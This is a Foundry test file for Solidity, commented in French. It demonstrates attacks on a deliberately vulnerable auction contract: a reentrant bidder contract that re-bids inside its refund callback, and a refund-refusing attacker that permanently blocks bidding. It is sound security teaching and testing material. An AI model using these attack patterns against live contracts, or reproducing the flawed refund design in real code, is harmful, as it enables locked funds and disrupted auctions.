// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test} from "forge-std/Test.sol";
import {VulnerableRefundAuction} from "../src/VulnerableRefundAuction.sol";
import {DosAttacker} from "../src/DosAttacker.sol";

/// Enchérisseur qui surenchérit pendant qu'on le rembourse.
contract ReentrantRefund {
    VulnerableRefundAuction public auction;
    uint256 public attackCount;

    constructor(VulnerableRefundAuction _auction) {
        auction = _auction;
    }

    function placeBid() external payable {
        auction.bid{value: msg.value}();
    }

    receive() external payable {
        if (attackCount == 0) {
            attackCount = 1;
            auction.bid{value: 3 ether}();
        }
    }
}

/// AVANT correction : rembourser pendant bid() permet de bloquer l'enchère.
contract VulnerableRefundAuctionTest is Test {
    VulnerableRefundAuction public auction;
    address public victim = makeAddr("victim");

    function setUp() public {
        auction = new VulnerableRefundAuction();
        vm.deal(victim, 1000 ether);
    }

    /// Le contrat de l'attaquant refuse son remboursement : plus personne ne peut surenchérir.
    function testDenialOfService() public {
        vm.prank(victim);
        auction.bid{value: 1 ether}();

        DosAttacker attacker = new DosAttacker();
        attacker.placeBid{value: 2 ether}(address(auction));

        vm.prank(victim);
        vm.expectRevert(bytes("Refund failed"));
        auction.bid{value: 3 ether}();

        // Même une offre cent fois plus élevée est refusée : le blocage est définitif.
        vm.prank(victim);
        vm.expectRevert(bytes("Refund failed"));
        auction.bid{value: 200 ether}();

        assertEq(auction.highestBidder(), address(attacker));
        assertEq(auction.highestBid(), 2 ether);
    }

    /// Reentrancy : l'état de l'enchère est corrompu, mais l'attaquant n'y gagne rien.
    function testReentrancyAttack() public {
        ReentrantRefund attacker = new ReentrantRefund(auction);
        vm.deal(address(attacker), 5 ether);

        vm.prank(victim);
        auction.bid{value: 1 ether}();
        attacker.placeBid{value: 2 ether}();
        vm.prank(victim);
        auction.bid{value: 2.5 ether}();

        // L'offre de 3 ETH acceptée pendant le rappel est écrasée par une offre plus basse.
        assertEq(attacker.attackCount(), 1);
        assertEq(auction.highestBidder(), victim);
        assertEq(auction.highestBid(), 2.5 ether);

        // 1 ETH de trop reste coincé dans le contrat : c'est la perte de l'attaquant (7 ETH engagés, 6 restants).
        assertEq(address(auction).balance, 3.5 ether);
        assertEq(address(attacker).balance, 6 ether);
    }
}
